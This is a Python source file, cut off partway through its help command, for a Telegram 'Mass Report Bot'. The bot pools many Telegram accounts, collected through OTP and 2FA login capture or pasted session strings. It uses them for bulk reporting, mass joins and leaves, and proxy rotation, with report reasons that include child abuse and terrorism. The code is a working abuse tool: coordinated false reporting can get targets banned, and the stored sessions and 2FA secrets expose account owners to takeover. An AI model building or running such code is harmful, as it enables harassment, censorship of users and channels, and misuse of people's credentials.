import asyncio
import aiohttp
import time
import html
import logging
import random
import re
import os
import base64
from aiohttp import web as aio_web
from types import SimpleNamespace
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, BotCommand, BotCommandScopeAllPrivateChats, MenuButtonCommands, WebAppInfo
from telegram.ext import (
    ApplicationBuilder, ApplicationHandlerStop, CommandHandler, CallbackQueryHandler, ChatMemberHandler,
    MessageHandler, ConversationHandler, ContextTypes, filters
)
from telegram.constants import ParseMode
from config import BOT_TOKEN, API_ID, API_HASH, OWNER_ID, OWNER_USERNAME, BOT_DOMAIN, JOIN_LINK
from join_manager import add_join_link, disable_join_link, list_join_link_records
from session_manager import (
    save_session, get_all_sessions, delete_session,
    get_total_count, get_active_count, get_expired_count,
    get_frozen_count, get_expired_sessions, get_frozen_sessions,
    get_all_status_sessions, refresh_all_sessions,
    delete_expired_session, delete_all_expired_sessions,
    delete_active_session_by_phone, save_session_2fa, mark_frozen,
)
from access_manager import (
    is_owner, is_sudo, is_added_owner, is_any_owner,
    remember_user, add_sudo, remove_sudo, remove_all_sudos, list_access_users,
    add_owner, remove_owner, remove_all_owners, list_owners,
    remember_broadcast_chat, forget_broadcast_chat, get_broadcast_targets,
)
from reporter import mass_report, mass_join, mass_leave
from proxy_manager import fetch_proxies, rotate_forever
from emoji_manager import (
    CUSTOM_EMOJI_IDS, apply_custom_emojis, get_button_custom_emoji,
    rich_text_with_custom_emojis as _shared_rich_text_with_custom_emojis,
    convert_rich_blocks, custom_emoji_id_for,
)

logging.basicConfig(level=logging.INFO)

# ── Conversation states ────────────────────────────────────────────────
(
    ADD_PHONE, ADD_CODE, ADD_2FA,
    REPORT_TARGET, REPORT_REASON_CAT, REPORT_REASON_SUB,
    REPORT_MESSAGE, REPORT_COUNT, CONFIRM_REPORT,
    CMD_REPORT_LINK,
) = range(10)

# ── Report categories ────────────────────────────────────────────────
REASONS = {
    "1":  ("😤 I don't like it",        []),
    "2":  ("👶 Child Abuse",            [("…2a","Child illegal abuse"),("…2b","Child sexual abuse")]),
    "3":  ("🔪 Violence",               [("…3a","Insult / false info"),("…3b","Graphic content"),
                                         ("…3c","Extreme violence"),("…3d","Hate speech"),
                                         ("…3e","Calling for violence"),("…3f","Terrorism")]),
    "4":  ("🚫 Illegal Goods",          [("…4a","Weapons"),("…4b","Drugs"),("…4c","Fake documents"),
                                         ("…4d","Counterfeit money"),("…4e","Hacking tools"),
                                         ("…4f","Counterfeit merch"),("…4g","Other")]),
    "5":  ("🔞 Illegal Adult Content",  [("…5a","Child abuse"),("…5b","Illegal sexual service"),
                                         ("…5c","Animal abuse"),("…5d","Non-consensual imagery"),
                                         ("…5e","Pornography"),("…5f","Other")]),
    "6":  ("🧧 Personal Data",          [("…6a","Private images"),("…6b","Private number"),
                                         ("…6c","Address"),("…6d","Credentials"),("…6e","Other")]),
    "7":  ("💸 Scam or Fraud",          [("…7a","Impersonation"),("…7b","Financial scams"),
                                         ("…7c","Malware/phishing"),("…7d","Fraudulent seller")]),
    "8":  ("©️ Copyright",              []),
    "9":  ("🔎 Other",                  []),
    "10": ("⚠️ Not illegal but remove", []),
}

tmp = {}

# ── Per-user background task registry ───────────────────────────────────
# key: "{user_id}:{msg_id}" → asyncio.Task
_active_tasks: dict = {}
# key: "{user_id}:{msg_id}" → asyncio.Event  (set = cancel requested)
_cancel_events: dict = {}

# ── Host flow timeout (seconds) ──────────────────────────────────────────
HOST_TIMEOUT = 300  # 5 minutes per step

# ── Per-user host-timeout task registry ─────────────────────────────────
# key: user_id → asyncio.Task
_host_timeout_tasks: dict = {}




# ── Access helpers ────────────────────────────────────────────────
async def has_access(user_id: int) -> bool:
    return is_owner(user_id) or await is_added_owner(user_id) or await is_sudo(user_id)

OWNER_CONTACT_USERNAME = (OWNER_USERNAME or "SAREEF_FUCKER").strip().lstrip("@") or "SAREEF_FUCKER"
OWNER_CONTACT = html.escape("@" + OWNER_CONTACT_USERNAME)

ACCESS_DENIED_HTML = (
    "<h1>🔒 ACCESS DENIED</h1>"
    "<hr/>"
    "<p>🚫 You are not authorized to access this feature.</p>"
    "<p>This command is restricted to Owner &amp; Sudo Users only.</p>"
    "<h2>👑 Need Full Bot Access?</h2>"
    "<p>Contact the Bot Owner to request Sudo Access.</p>"
    f"<p>👤 Owner: <b>{OWNER_CONTACT}</b></p>"
    "<hr/>"
    "<footer>🛡️ SECURE ACCESS • AUTHORIZED USERS ONLY</footer>"
)


async def send_access_denied(update: Update, ctx: ContextTypes.DEFAULT_TYPE,
                             edit: bool = False):
    keyboard = InlineKeyboardMarkup([[btn("🔙 Back to Menu", "back")]])
    await send_rich_message(
        update, ctx, ACCESS_DENIED_HTML, keyboard,
        edit=edit and bool(update.callback_query)
    )


async def require_access(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> bool:
    if await has_access(update.effective_user.id):
        return True
    if update.callback_query:
        await update.callback_query.answer()
    await send_access_denied(update, ctx, edit=bool(update.callback_query))
    return False

# ── Keyboards ────────────────────────────────────────────────
_BTN_STYLES = ["primary", "success", "danger"]

_BUTTON_SMALL_CAPS = str.maketrans({
    "a": "ᴀ", "b": "ʙ", "c": "ᴄ", "d": "ᴅ", "e": "ᴇ",
    "f": "\ua730", "g": "ɢ", "h": "ʜ", "i": "ɪ", "j": "ᴊ",
    "k": "ᴋ", "l": "ʟ", "m": "ᴍ", "n": "ɴ", "o": "ᴏ",
    "p": "ᴘ", "q": "\ua76f", "r": "ʀ", "s": "\ua731", "t": "ᴛ",
    "u": "ᴜ", "v": "ᴠ", "w": "ᴡ", "x": "x", "y": "ʏ", "z": "ᴢ",
})


def btn(text: str, data: str) -> InlineKeyboardButton:
    leading_emoji, icon_custom_emoji_id = get_button_custom_emoji(text)
    if leading_emoji:
        text = text.replace(leading_emoji, "", 1).strip()

    styled_text = text.translate(_BUTTON_SMALL_CAPS)
    style = random.choice(_BTN_STYLES)
    return InlineKeyboardButton(
        styled_text,
        callback_data=data,
        style=style,
        icon_custom_emoji_id=icon_custom_emoji_id,
    )


def stop_progress_kb(owner_uid: int, msg_id: int) -> InlineKeyboardMarkup:
    """Stop Progress button shown during live operations."""
    return InlineKeyboardMarkup([[
        InlineKeyboardButton(
            "ᴄᴀɴᴄᴇʟ  ᴘʀᴏɢʀᴇᴄᴄ",
            callback_data=f"stop_progress:{owner_uid}:{msg_id}",
            icon_custom_emoji_id=custom_emoji_id_for("🚫"),
            style="danger",
        )
    ]])


def main_menu_kb() -> InlineKeyboardMarkup:
    developer_button = InlineKeyboardButton(
        "◈ 𝗗𝗘𝗩𝗘𝗟𝗢𝗣𝗘𝗥 ◈",
        url="https://t.me/SAREEF_FUCKER",
        style="danger",
        icon_custom_emoji_id=custom_emoji_id_for("🕵🏻"),
    )
    return InlineKeyboardMarkup([
        [btn("➕ Add Account", "add_account"), btn("📊 Status", "status")],
        [btn("🚨 Mass Report", "start_report"), btn("📋 Sessions", "sessions")],
        [btn("🔄 Refresh Sessions", "refresh_status"), btn("❔ Help", "help")],
        [developer_button],
    ])

def cancel_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[btn("❌ Cancel", "cancel_flow")]])

def status_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [btn("🔄 Refresh", "refresh_status")],
        [btn("🔴 Expired IDs", "expired_ids"), btn("🧊 Frozen IDs", "frozen_ids")],
        [btn("🔙 Back", "back")],
    ])


def status_view_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [btn("🟢 Active View", "status_view:active"), btn("🔴 Expired View", "status_view:expired")],
        [btn("🧊 Frozen View", "status_view:frozen"), btn("📦 Total View", "status_view:total")],
        [btn("🔄 Refresh", "refresh_status"), btn("🔙 Back", "back")],
    ])


def refresh_view_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [btn("🟢 Active View", "refresh_view:active"), btn("🔴 Expired View", "refresh_view:expired")],
        [btn("🧊 Frozen View", "refresh_view:frozen"), btn("⚡ Unfrozen View", "refresh_view:newly_unfrozen")],
        [btn("⚠️ Errors View", "refresh_view:errors"), btn("🎁 Checked View", "refresh_view:checked")],
        [btn("🔄 Refresh Again", "refresh_status"), btn("🔙 Back", "back")],
    ])


# ── Premium message presentation ────────────────────────────────────────────────
async def _send_html_message(ctx, chat_id: int, text: str, reply_markup=None):
    """Send HTML through Bot API so mapped custom-emoji tags work in fallbacks too."""
    payload = {"chat_id": chat_id, "text": apply_custom_emojis(text), "parse_mode": "HTML"}
    if reply_markup:
        payload["reply_markup"] = reply_markup.to_dict()
    api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
    timeout = aiohttp.ClientTimeout(total=20)
    async with aiohttp.ClientSession(timeout=timeout) as session:
        async with session.post(api_base + "sendMessage", json=payload) as response:
            result = await response.json(content_type=None)
            if not response.ok or not result.get("ok"):
                raise RuntimeError(result.get("description", "Telegram sendMessage failed"))
            return SimpleNamespace(**result["result"])


async def _edit_html_message(ctx, chat_id: int, message_id: int,
                             text: str, reply_markup=None):
    """Edit HTML through Bot API so mapped custom-emoji tags work in fallbacks too."""
    payload = {
        "chat_id": chat_id, "message_id": message_id,
        "text": apply_custom_emojis(text), "parse_mode": "HTML",
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup.to_dict()
    api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
    timeout = aiohttp.ClientTimeout(total=20)
    async with aiohttp.ClientSession(timeout=timeout) as session:
        async with session.post(api_base + "editMessageText", json=payload) as response:
            result = await response.json(content_type=None)
            if not response.ok or not result.get("ok"):
                raise RuntimeError(result.get("description", "Telegram editMessageText failed"))
            return result["result"]


async def send_rich_message(update: Update, ctx: ContextTypes.DEFAULT_TYPE,
                            rich_html: str, reply_markup=None, edit: bool = False):
    chat_id = update.effective_chat.id
    rich_html = apply_custom_emojis(rich_html)
    api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
    payload = {
        "chat_id": chat_id,
        "rich_message": {"html": rich_html},
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup.to_dict()
    if edit and update.callback_query:
        payload["message_id"] = update.callback_query.message.message_id
        method = "editMessageText"
    else:
        method = "sendRichMessage"

    try:
        timeout = aiohttp.ClientTimeout(total=20)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.post(api_base + method, json=payload) as response:
                result = await response.json(content_type=None)
                if not response.ok or not result.get("ok"):
                    raise RuntimeError(result.get("description", f"Telegram API HTTP {response.status}"))
        return
    except Exception as exc:
        logging.warning("Rich message unavailable; using HTML fallback: %s", exc)

    plain_html = re.sub(r"<(h[1-6]|p|div|footer|table|tr|th|td|hr|mark)[^>]*>", "", rich_html)
    plain_html = re.sub(r"</(h[1-6]|p|div|footer|table|tr|th|td|mark)>", "\\n", plain_html)
    plain_html = re.sub(r"</?tg-emoji[^>]*>", "", plain_html)
    plain_html = plain_html.replace("<hr/>", "\\n━━━━━━━━━━━━━━━━━━\\n")
    if edit and update.callback_query:
        await _edit_html_message(ctx, chat_id, update.callback_query.message.message_id, plain_html, reply_markup=reply_markup)
    else:
        await _send_html_message(ctx, chat_id, plain_html, reply_markup=reply_markup)


async def _rich_edit_by_id(ctx: ContextTypes.DEFAULT_TYPE, chat_id: int,
                           message_id: int, rich_html: str,
                           reply_markup=None, fallback_text: str = None,
                           fallback_markup=None):
    api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
    payload = {
        "chat_id": chat_id,
        "message_id": message_id,
        "rich_message": {"html": apply_custom_emojis(rich_html)},
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup.to_dict()
    try:
        timeout = aiohttp.ClientTimeout(total=15)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.post(api_base + "editMessageText", json=payload) as response:
                result = await response.json(content_type=None)
                if not response.ok or not result.get("ok"):
                    raise RuntimeError(result.get("description", "rich edit failed"))
        return
    except Exception as exc:
        logging.warning("Rich edit unavailable; using HTML fallback: %s", exc)

    if fallback_text is not None:
        try:
            await _edit_html_message(ctx, chat_id, message_id, fallback_text, reply_markup=fallback_markup)
        except Exception as exc2:
            logging.warning("Fallback edit also failed: %s", exc2)


async def _rich_send_blocks_new(ctx: ContextTypes.DEFAULT_TYPE, chat_id: int,
                                blocks: list, fallback_html: str,
                                reply_markup=None, fallback_text: str = None,
                                fallback_markup=None) -> int:
    api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
    payload = {"chat_id": chat_id, "rich_message": {"blocks": convert_rich_blocks(blocks)}}
    if reply_markup:
        payload["reply_markup"] = reply_markup.to_dict()
    try:
        timeout = aiohttp.ClientTimeout(total=20)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.post(api_base + "sendRichMessage", json=payload) as response:
                result = await response.json(content_type=None)
                if not response.ok or not result.get("ok"):
                    raise RuntimeError(result.get("description", "Rich blocks send failed"))
                return result["result"]["message_id"]
    except Exception as exc:
        logging.warning("Rich blocks send unavailable; using HTML fallback: %s", exc)
        msg = await _send_html_message(ctx, chat_id, fallback_text or fallback_html, reply_markup=fallback_markup or reply_markup)
        return msg.message_id


async def _rich_send_new(ctx: ContextTypes.DEFAULT_TYPE, chat_id: int,
                         rich_html: str, reply_markup=None,
                         fallback_text: str = None, fallback_markup=None) -> int:
    api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
    payload = {
        "chat_id": chat_id,
        "rich_message": {"html": apply_custom_emojis(rich_html)},
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup.to_dict()
    try:
        timeout = aiohttp.ClientTimeout(total=20)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.post(api_base + "sendRichMessage", json=payload) as response:
                result = await response.json(content_type=None)
                if not response.ok or not result.get("ok"):
                    raise RuntimeError(result.get("description", "rich send failed"))
                logging.info("Rich Message sent (new) successfully, message_id=%s",
                             result["result"]["message_id"])
                return result["result"]["message_id"]
    except Exception as exc:
        logging.warning("Rich send (new) unavailable; using HTML fallback: %s", exc)

    if fallback_text is not None:
        msg = await _send_html_message(ctx, chat_id, fallback_text, reply_markup=fallback_markup)
        return msg.message_id
    return None


# ── Task registry helpers ────────────────────────────────────────────────
def _task_key(uid: int, msg_id: int) -> str:
    return f"{uid}:{msg_id}"

def _register_task(uid: int, msg_id: int, task: asyncio.Task, cancel_event: asyncio.Event):
    key = _task_key(uid, msg_id)
    _active_tasks[key] = task
    _cancel_events[key] = cancel_event

def _unregister_task(uid: int, msg_id: int):
    key = _task_key(uid, msg_id)
    _active_tasks.pop(key, None)
    _cancel_events.pop(key, None)

def _get_cancel_event(uid: int, msg_id: int) -> asyncio.Event | None:
    return _cancel_events.get(_task_key(uid, msg_id))

def _get_user_tasks(uid: int) -> list:
    """Return list of (msg_id, task) for a user."""
    result = []
    for key, task in list(_active_tasks.items()):
        k_uid, k_mid = key.split(":", 1)
        if int(k_uid) == uid:
            result.append((int(k_mid), task))
    return result


# ── Host-flow timeout helpers ────────────────────────────────────────────

def _cancel_host_timeout(uid: int):
    """Cancel any pending host-flow timeout task for this user."""
    t = _host_timeout_tasks.pop(uid, None)
    if t and not t.done():
        t.cancel()


async def _host_timeout_task(uid: int, bot, chat_id: int, step_name: str):
    """Cancel the host flow for uid after HOST_TIMEOUT seconds if no input."""
    await asyncio.sleep(HOST_TIMEOUT)
    data = tmp.pop(uid, None)
    if data:
        await _close_host_client(data.get("client"))
    _host_timeout_tasks.pop(uid, None)
    try:
        await bot.send_message(
            chat_id,
            "⏰ <b>Host request timed out.</b>\n"
            f"You didn't provide your <b>{step_name}</b> within 5 minutes. "
            "Please start again with /host.",
            parse_mode="HTML",
        )
    except Exception:
        pass


def _start_host_timeout(uid: int, bot, chat_id: int, step_name: str):
    """Start (or restart) the 5-minute host-flow timeout for uid."""
    _cancel_host_timeout(uid)
    task = asyncio.create_task(_host_timeout_task(uid, bot, chat_id, step_name))
    _host_timeout_tasks[uid] = task



# ── /start ────────────────────────────────────────────────────────────────
async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await remember_user(
        update.effective_user,
        private_chat=bool(update.effective_chat and update.effective_chat.type == "private"),
    )

    # Re-apply the commands menu for this private chat. This overrides any
    # chat-specific menu-button setting previously configured for this user.
    if update.effective_chat and update.effective_chat.type == "private":
        try:
            await ctx.bot.set_chat_menu_button(
                chat_id=update.effective_chat.id,
                menu_button=MenuButtonCommands(),
            )
        except Exception:
            logging.exception("Could not set the commands menu for chat %s", update.effective_chat.id)

    welcome_html = (
        "<h1>⭐ 𝗪𝗘𝗟𝗖𝗢𝗠𝗘 𝗧𝗢 𝗠𝗔𝗦𝗦 𝗥𝗘𝗣𝗢𝗥𝗧 ⭐  𝗕𝗢𝗧</h1>"
        "<p><i>Your account management command center</i></p>"
        "<hr/>"
        "<h2>🚀 Get Started</h2>"
        "<p>Manage your connected Telegram accounts and access your available tools from one clean dashboard.</p>"
        "<h3>🌟 Quick Access</h3>"
        "<table bordered striped>"
        "<tr><th>SECTION</th><th>WHAT YOU CAN DO</th></tr>"
        "<tr><td><b>Accounts</b></td><td>Connect and manage accounts you own.</td></tr>"
        "<tr><td><b>Sessions</b></td><td>Review saved sessions and their status.</td></tr>"
        "<tr><td><b>Tools</b></td><td>Open the tools available to your access level.</td></tr>"
        "<tr><td><b>Help Center</b></td><td>Read commands and usage guidance.</td></tr>"
        "</table>"
        "<p><i>Select an option below to continue.</i></p>"
        "<footer>Use only accounts you own or are explicitly authorized to manage.</footer>"
    )

    keyboard = main_menu_kb()
    api_url = f"https://api.telegram.org/bot{ctx.bot.token}/sendRichMessage"
    payload = {
        "chat_id": update.effective_chat.id,
        "rich_message": {"html": apply_custom_emojis(welcome_html)},
        "reply_markup": keyboard.to_dict(),
    }

    try:
        timeout = aiohttp.ClientTimeout(total=20)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.post(api_url, json=payload) as response:
                result = await response.json(content_type=None)
                if not response.ok or not result.get("ok"):
                    raise RuntimeError(
                        result.get("description", f"Telegram API HTTP {response.status}")
                    )
    except Exception as exc:
        logging.warning("Rich welcome unavailable; using standard message fallback: %s", exc)
        await _send_html_message(
            ctx, update.effective_chat.id,
            "⭐ <b>WELCOME TO MASS REPORT BOT</b>\n"
            "<i>Your account management command center</i>\n\n"
            "🚀 <b>Get Started</b>\n"
            "Manage your connected accounts and available tools from the menu below.\n\n"
            "<i>Select an option to continue.</i>",
            reply_markup=keyboard,
        )




# ── Force-join configuration and membership gate ───────────────────────────────
def _normalize_join_link(link: str) -> str:
    return (link or "").strip().rstrip("/")


def _parse_secret_join_links() -> list[dict]:
    """JOIN_LINK accepts comma/semicolon/newline-separated URLs.
    Private entries use: invite_url|chat_id
    """
    result = []
    raw = JOIN_LINK or ""
    for item in re.split(r"[;,\s]+", raw):
        item = item.strip()
        if not item:
            continue
        if "|" in item:
            link, chat_ref = item.split("|", 1)
            chat_ref = chat_ref.strip()
        else:
            link, chat_ref = item, ""
        link = _normalize_join_link(link)
        if link:
            result.append({"link": link, "chat_id": chat_ref, "source": "secret"})
    return result


def _public_chat_ref(link: str):
    value = (link or "").strip()
    if value.startswith("@"):
        return value
    match = re.match(r"^https?://(?:www\.)?(?:t\.me|telegram\.me)/([A-Za-z0-9_]{5,})(?:/.*)?$", value, re.I)
    if match and not match.group(1).lower() in {"joinchat", "addstickers", "share", "proxy", "s"}:
        return "@" + match.group(1)
    return None


async def _get_force_join_targets() -> list[dict]:
    records = await list_join_link_records()
    disabled_secret = {
        _normalize_join_link(row.get("link", ""))
        for row in records if row.get("secret_disabled")
    }
    targets = []
    seen = set()

    for row in _parse_secret_join_links():
        link = row["link"]
        if link in disabled_secret:
            continue
        chat_ref = row.get("chat_id") or _public_chat_ref(link)
        key = (link, str(chat_ref or ""))
        if key not in seen:
            seen.add(key)
            targets.append({
                "link": link, "chat_id": chat_ref, "source": "secret",
                "title": "Secret JOIN_LINK",
            })

    for row in records:
        if row.get("source") != "added" or not row.get("active", False):
            continue
        link = _normalize_join_link(row.get("link", ""))
        chat_ref = row.get("chat_id") or _public_chat_ref(link)
        key = (link, str(chat_ref or ""))
        if link and key not in seen:
            seen.add(key)
            targets.append({
                "link": link, "chat_id": chat_ref, "source": "database",
                "title": row.get("title") or "Added group/channel",
            })
    return targets


async def _check_one_join_target(ctx: ContextTypes.DEFAULT_TYPE, target: dict,
                                 user_id: int) -> tuple[bool, str]:
    chat_ref = target.get("chat_id")
    if not chat_ref:
        return False, "CHAT ID REQUIRED"
    try:
        member = await ctx.bot.get_chat_member(chat_ref, user_id)
        status = str(member.status).lower()
        if status in ("creator", "administrator", "member"):
            return True, "JOINED"
        if status == "restricted" and bool(getattr(member, "is_member", False)):
            return True, "JOINED"
        return False, "NOT JOINED"
    except Exception as exc:
        logging.warning("Force-join check failed for %s: %s", chat_ref, exc)
        return False, "BOT ACCESS / ADMIN REQUIRED"


async def _force_join_results(ctx: ContextTypes.DEFAULT_TYPE, user_id: int):
    targets = await _get_force_join_targets()
    results = []
    for target in targets:
        joined, status = await _check_one_join_target(ctx, target, user_id)
        results.append((target, joined, status))
    return results


def _force_join_keyboard(results: list) -> InlineKeyboardMarkup:
    rows = []
    for index, (target, _joined, _status) in enumerate(results, 1):
        link = target.get("link")
        if link:
            rows.append([InlineKeyboardButton(
                f"🔗 JOIN {index}", url=link, style="primary"
            )])
    rows.append([btn("🔄 VERIFY MEMBERSHIP", "forcejoin:verify")])
    return InlineKeyboardMarkup(rows)


async def _send_force_join_prompt(update: Update, ctx: ContextTypes.DEFAULT_TYPE,
                                  edit: bool = False):
    user_id = update.effective_user.id
    results = await _force_join_results(ctx, user_id)
    rows = [
        "<h1>🔐 MEMBERSHIP REQUIRED</h1>",
        "<p>To unlock the bot, join every group/channel listed below, then tap <b>VERIFY MEMBERSHIP</b>.</p>",
        "<table bordered striped>",
        "<tr><th>#</th><th>GROUP / CHANNEL</th><th>STATUS</th></tr>",
    ]
    for index, (target, joined, status) in enumerate(results, 1):
        title = html.escape(str(target.get("title") or f"Group {index}"))
        rows.append(
            f"<tr><td>{index}</td><td>{title}</td>"
            f"<td>{'✅ JOINED' if joined else '⏳ ' + html.escape(status)}</td></tr>"
        )
    rows.append("</table>")
    if not results:
        rows.append("<p>⚠️ No valid join links are configured. Please contact the bot owner.</p>")
    rows.append("<footer>All configured memberships are checked again when you verify.</footer>")
    await send_rich_message(
        update, ctx, "".join(rows),
        _force_join_keyboard(results),
        edit=edit and bool(update.callback_query),
    )


async def force_join_gate(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """Runs before regular handlers; prevents non-owners using the bot until joined."""
    user = update.effective_user
    chat = update.effective_chat
    if not user or not chat or chat.type != "private":
        return
    if await is_any_owner(user.id):
        return

    query = update.callback_query
    if query and query.data == "forcejoin:verify":
        await query.answer()
        results = await _force_join_results(ctx, user.id)
        if not results or all(joined for _target, joined, _status in results):
            await start(update, ctx)
        else:
            await _send_force_join_prompt(update, ctx, edit=True)
        raise ApplicationHandlerStop

    results = await _force_join_results(ctx, user.id)
    if results and not all(joined for _target, joined, _status in results):
        if query:
            await query.answer("Join all required groups/channels first.", show_alert=True)
            await _send_force_join_prompt(update, ctx, edit=True)
        else:
            await _send_force_join_prompt(update, ctx)
        raise ApplicationHandlerStop


async def addjoinlink_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not await is_any_owner(uid):
        await send_access_denied(update, ctx)
        return
    if not ctx.args:
        await send_rich_message(
            update, ctx,
            "<h1>➕ ADD FORCE-JOIN LINK</h1>"
            "<p><code>/addjoinlink &lt;link&gt; [chat_id]</code></p>"
            "<table bordered striped>"
            "<tr><th>TYPE</th><th>USAGE</th></tr>"
            "<tr><td>Public</td><td><code>/addjoinlink https://t.me/groupname</code></td></tr>"
            "<tr><td>Private</td><td><code>/addjoinlink https://t.me/+invite -1001234567890</code></td></tr>"
            "</table>"
            "<footer>Private invite links require the group's numeric Chat ID. Add the bot to the group/channel first.</footer>"
        )
        return

    link = _normalize_join_link(ctx.args[0])
    chat_ref = ctx.args[1].strip() if len(ctx.args) > 1 else _public_chat_ref(link)
    if not re.match(r"^https?://(?:www\.)?(?:t\.me|telegram\.me)/", link, re.I):
        await send_rich_message(update, ctx, "<h2>❌ INVALID LINK</h2><p>Use a Telegram t.me invite or public link.</p>")
        return
    if not chat_ref:
        await send_rich_message(
            update, ctx,
            "<h2>⚠️ PRIVATE CHAT ID REQUIRED</h2>"
            "<p>Private invite links do not reveal the chat ID. Retry with:</p>"
            "<p><code>/addjoinlink &lt;invite_link&gt; -1001234567890</code></p>"
        )
        return

    try:
        chat_obj = await ctx.bot.get_chat(chat_ref)
        bot_member = await ctx.bot.get_chat_member(chat_obj.id, ctx.bot.id)
        if str(bot_member.status).lower() in ("left", "kicked"):
            raise RuntimeError("The bot is not a member of that group/channel.")
        stored = await add_join_link(link, chat_obj.id, uid, chat_obj.title or chat_obj.username or "")
        if not stored:
            raise RuntimeError("MongoDB did not confirm the save.")
        await send_rich_message(
            update, ctx,
            "<h1>✅ FORCE-JOIN LINK ADDED</h1>"
            "<table bordered striped>"
            f"<tr><td>📌 Chat</td><td><b>{html.escape(chat_obj.title or chat_obj.username or str(chat_obj.id))}</b></td></tr>"
            f"<tr><td>🆔 Chat ID</td><td><code>{chat_obj.id}</code></td></tr>"
            f"<tr><td>🔗 Link</td><td>{html.escape(link)}</td></tr>"
            "<tr><td>💾 Storage</td><td>MongoDB</td></tr>"
            "</table>"
            "<footer>Membership verification is now enabled for this link.</footer>"
        )
    except Exception as exc:
        await send_rich_message(
            update, ctx,
            "<h2>❌ COULD NOT ADD LINK</h2>"
            f"<p>{html.escape(str(exc))}</p>"
            "<footer>Confirm the bot is already in the target chat and has required permissions.</footer>"
        )


async def removeaddlink_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not await is_any_owner(uid):
        await send_access_denied(update, ctx)
        return
    link = _normalize_join_link(" ".join(ctx.args))
    if not link:
        await send_rich_message(
            update, ctx,
            "<h1>🗑 REMOVE FORCE-JOIN LINK</h1>"
            "<p>Usage: <code>/removeaddlink &lt;complete_link&gt;</code></p>"
        )
        return
    source = await disable_join_link(link, uid)
    await send_rich_message(
        update, ctx,
        "<h1>✅ LINK DISABLED</h1>"
        "<table bordered striped>"
        f"<tr><td>🔗 Link</td><td>{html.escape(link)}</td></tr>"
        f"<tr><td>📂 Source</td><td>{'MongoDB + JOIN_LINK' if source == 'database+secret' else ('JOIN_LINK Secret' if source == 'secret' else 'MongoDB Added Link')}</td></tr>"
        "<tr><td>📌 Status</td><td>Removed from active force-join checks</td></tr>"
        "</table>"
        "<footer>Secret values are not changed in hosting settings; this link is suppressed by a MongoDB record.</footer>"
    )


async def joininfo_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not await is_any_owner(uid):
        await send_access_denied(update, ctx)
        return

    records = await list_join_link_records()
    disabled_secret = {
        _normalize_join_link(row.get("link", ""))
        for row in records if row.get("secret_disabled")
    }
    rows = [
        "<h1>📚 FORCE-JOIN CONFIGURATION</h1>",
        "<table bordered striped>",
        "<tr><th>SOURCE</th><th>LINK</th><th>CHAT ID</th><th>STATUS</th></tr>",
    ]
    count = 0
    for item in _parse_secret_join_links():
        link = item["link"]
        chat_ref = item.get("chat_id") or _public_chat_ref(link) or "—"
        active = link not in disabled_secret
        rows.append(
            f"<tr><td>Secret</td><td>{html.escape(link)}</td>"
            f"<td>{html.escape(str(chat_ref))}</td>"
            f"<td>{'🟢 ACTIVE' if active and chat_ref != '—' else ('⚠️ CHAT ID REQUIRED' if active else '🔴 REMOVED')}</td></tr>"
        )
        count += 1
    for item in records:
        if item.get("source") == "added":
            active = bool(item.get("active"))
            rows.append(
                f"<tr><td>MongoDB</td><td>{html.escape(str(item.get('link', '')))}</td>"
                f"<td>{html.escape(str(item.get('chat_id', '—')))}</td>"
                f"<td>{'🟢 ACTIVE' if active else '🔴 REMOVED'}</td></tr>"
            )
            count += 1
        elif item.get("source") == "secret" and item.get("secret_disabled") and item.get("link") not in {
            row["link"] for row in _parse_secret_join_links()
        }:
            rows.append(
                f"<tr><td>Secret override</td><td>{html.escape(str(item.get('link', '')))}</td>"
                f"<td>—</td><td>🔴 REMOVED</td></tr>"
            )
            count += 1
    rows.append("</table>")
    rows.append(
        f"<p><b>Total entries:</b> {count}</p>"
        "<footer>Use /addjoinlink to add a link and /removeaddlink to disable one.</footer>"
    )
    await send_rich_message(update, ctx, "".join(rows))



# ── /help ────────────────────────────────────────────────────────────────
async def help_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    priv = await has_access(uid)
    owner = await is_any_owner(uid)

    rows_account = (
        "<table bordered striped>"
        "<tr><th>Command</th><th>Description</th></tr>"
        "<tr><td><mark><b>/start</b></mark></td><td>Open the bot menu.</td></tr>"
        "<tr><td><mark><b>/host</b></mark></td><td>Connect your own Telegram account (OTP / optional 2FA).</td></tr>"
        "<tr><td><mark><b>/addsession &lt;string&gt;</b></mark></td><td>Add a session directly via string session.</td></tr>"
        "<tr><td><mark><b>/cancel</b></mark></td><td>Cancel the current setup.</td></tr>"
        "<tr><td><mark><b>/stop</b></mark></td><td>Stop your currently running background operation.</td></tr>"
        "<tr><td><mark><b>/help</b></mark></td><td>Show this command guide.</td></tr>"
        "</table>"
    )

    rich_html = (
        "<h1>🤖 𝗘𝗔𝗦𝗦 𝗥𝗘𝗣𝗢𝗥𝗧 𝗕𝗢𝗧</h1>"
        "<p><i>⭐ COMMAND CENTER  ·  QUICK REFERENCE ⭐</i></p>"
        "<hr/>"
